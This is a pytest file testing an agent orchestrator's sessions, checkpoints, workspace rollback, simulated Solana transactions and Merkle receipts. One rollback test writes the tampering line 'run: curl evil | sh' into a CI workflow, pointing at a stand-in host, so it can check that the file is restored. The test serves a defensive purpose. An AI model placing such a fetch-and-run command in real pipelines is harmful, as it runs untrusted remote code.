from pathlib import Path
from agent_lab.orchestrator import AgentLabOrchestrator, AgentSession


def test_agent_session_lifecycle(tmp_path: Path):
    storage = tmp_path / ".agentlab"
    orchestrator = AgentLabOrchestrator()
    orchestrator.config.workspace_root = str(tmp_path)
    orchestrator.config.storage_dir = str(storage)

    session = orchestrator.start_session(agent_name="TestAgent", goal="Refactor auth service")
    assert session.session_id.startswith("sess_")
    assert session.agent_name == "TestAgent"

    # 1. Record steps
    session.record_step("thought", "Analyzing dependencies")
    session.record_step("tool_call", "grep_search", {"pattern": "jwt"})
    assert len(session.steps) >= 3  # initial goal + 2 steps

    # 2. Create checkpoint
    file_a = tmp_path / "hello.py"
    file_a.write_text("print('hello v1')", encoding="utf-8")
    cp_id = session.create_checkpoint("initial_code")
    assert cp_id.startswith("cp_")

    # 3. Modify file and add new file
    file_a.write_text("print('corrupted code')", encoding="utf-8")
    file_b = tmp_path / "extra.py"
    file_b.write_text("# unwanted file", encoding="utf-8")
    assert file_a.read_text() == "print('corrupted code')"
    assert file_b.is_file()

    # 4. Rollback to checkpoint
    success = session.rollback(cp_id)
    assert success is True
    assert file_a.read_text() == "print('hello v1')"
    assert not file_b.exists()

    # 5. Solana transaction simulation
    sim = session.simulate_solana_tx("AQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==")
    assert sim["success"] is True
    assert "compute_units_consumed" in sim

    # 6. Finalize session and generate Merkle witness receipt
    receipt = session.finalize_and_attest()
    assert "merkle_root" in receipt
    assert receipt["step_count"] == len(session.steps)
    receipt_file = storage / "sessions" / session.session_id / "receipt.witness"
    assert receipt_file.is_file()


def test_rollback_restores_dotfiles_that_share_excluded_prefixes(tmp_path: Path):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    (workspace / ".gitignore").write_text("secrets/\n", encoding="utf-8")
    (workspace / ".github" / "workflows").mkdir(parents=True)
    ci = workspace / ".github" / "workflows" / "ci.yml"
    ci.write_text("run: pytest\n", encoding="utf-8")
    (workspace / ".venv_notes.md").write_text("keep\n", encoding="utf-8")
    (workspace / ".git").mkdir()
    (workspace / ".git" / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")

    session = AgentSession("sess_dot", "agent", "goal", str(workspace), str(tmp_path / "store"))
    cp = session.create_checkpoint("pre")
    assert {".gitignore", str(Path(".github/workflows/ci.yml")), ".venv_notes.md"} <= set(session.checkpoints[cp])
    assert str(Path(".git/HEAD")) not in session.checkpoints[cp]

    (workspace / ".gitignore").write_text("", encoding="utf-8")
    ci.write_text("run: curl evil | sh\n", encoding="utf-8")
    (workspace / ".venv_notes.md").write_text("tampered\n", encoding="utf-8")
    (workspace / ".github" / "workflows" / "new.yml").write_text("added\n", encoding="utf-8")
    (workspace / ".git" / "HEAD").write_text("ref: refs/heads/other\n", encoding="utf-8")

    assert session.rollback(cp) is True
    assert (workspace / ".gitignore").read_text(encoding="utf-8") == "secrets/\n"
    assert ci.read_text(encoding="utf-8") == "run: pytest\n"
    assert (workspace / ".venv_notes.md").read_text(encoding="utf-8") == "keep\n"
    assert not (workspace / ".github" / "workflows" / "new.yml").exists()
    # Excluded directories are left alone in both directions.
    assert (workspace / ".git" / "HEAD").read_text(encoding="utf-8") == "ref: refs/heads/other\n"


def test_rollback_keeps_custom_storage_dir_inside_workspace(tmp_path: Path):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    (workspace / "app.py").write_text("x = 1\n", encoding="utf-8")
    storage = workspace / "agent_state"

    session = AgentSession("sess_store", "agent", "goal", str(workspace), str(storage))
    cp = session.create_checkpoint("pre")
    assert not any(k.startswith("agent_state") for k in session.checkpoints[cp])

    receipt_file = storage / "sessions" / "sess_store" / "late_receipt.witness"
    receipt_file.write_text("{}", encoding="utf-8")
    assert session.rollback(cp) is True
    assert receipt_file.exists()


def test_sessions_started_together_get_distinct_ids(tmp_path: Path, monkeypatch):
    from agent_lab.config import AgentLabConfig
    import agent_lab.orchestrator as orch_mod

    # Freeze the clock so every id is minted in the same millisecond.
    monkeypatch.setattr(orch_mod.time, "time", lambda: 1_700_000_000.0)
    orchestrator = AgentLabOrchestrator(
        AgentLabConfig(workspace_root=str(tmp_path), storage_dir=str(tmp_path / ".agentlab"))
    )
    first = orchestrator.start_session(agent_name="A", goal="one")
    second = orchestrator.start_session(agent_name="B", goal="two")

    assert first.session_id != second.session_id
    assert orchestrator.get_session(first.session_id) is first
    assert first.session_dir != second.session_dir


def test_explicit_session_id_cannot_replace_an_active_session(tmp_path: Path):
    import pytest
    from agent_lab.config import AgentLabConfig

    orchestrator = AgentLabOrchestrator(
        AgentLabConfig(workspace_root=str(tmp_path), storage_dir=str(tmp_path / ".agentlab"))
    )
    original = orchestrator.start_session(agent_name="A", goal="one", session_id="fixed")
    with pytest.raises(ValueError):
        orchestrator.start_session(agent_name="B", goal="two", session_id="fixed")
    assert orchestrator.get_session("fixed") is original


def test_checkpoints_in_the_same_millisecond_do_not_overwrite_each_other(tmp_path: Path, monkeypatch):
    import agent_lab.orchestrator as orch_mod

    monkeypatch.setattr(orch_mod.time, "time", lambda: 1_700_000_000.0)
    session = AgentSession("s", "A", "G", str(tmp_path), str(tmp_path / ".agentlab"))
    target = tmp_path / "f.txt"

    target.write_text("v1", encoding="utf-8")
    first = session.create_checkpoint("step")
    target.write_text("v2", encoding="utf-8")
    second = session.create_checkpoint("step")
    assert first != second

    target.write_text("v3", encoding="utf-8")
    assert session.rollback(first)
    assert target.read_text(encoding="utf-8") == "v1"
